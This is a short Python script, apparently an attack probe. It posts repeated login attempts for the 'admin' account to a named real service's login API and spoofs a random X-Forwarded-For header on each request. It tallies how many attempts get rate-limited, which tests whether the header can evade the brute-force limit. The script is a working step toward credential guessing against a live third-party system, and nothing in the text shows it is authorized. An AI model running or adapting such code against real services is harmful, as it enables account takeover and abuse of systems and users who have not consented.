import requests, time, random
requests.packages.urllib3.disable_warnings()
H={"User-Agent":"Mozilla/5.0"}
url="https://api.apifox.com/api/v1/system/user-login"
def rnd_ip(): return ".".join(str(random.randint(1,254)) for _ in range(4))
# wait a bit for prior limit window
time.sleep(3)
print("=== random XFF, 20 attempts ===")
cnt_limited=0; cnt_norm=0
for i in range(20):
    h=dict(H); h["X-Forwarded-For"]=rnd_ip()
    try:
        r=requests.post(url,json={"account":"admin","password":"q%d"%i},headers=h,timeout=15,verify=False)
        t=r.text
    except Exception as e:
        t="ERR:"+repr(e)[:60]
    if "401007" in t: cnt_limited+=1
    elif "401001" in t: cnt_norm+=1
    print(i, ("LIMITED" if "401007" in t else ("NORM" if "401001" in t else t[:80])))
    time.sleep(0.03)
print("limited=",cnt_limited,"norm=",cnt_norm)
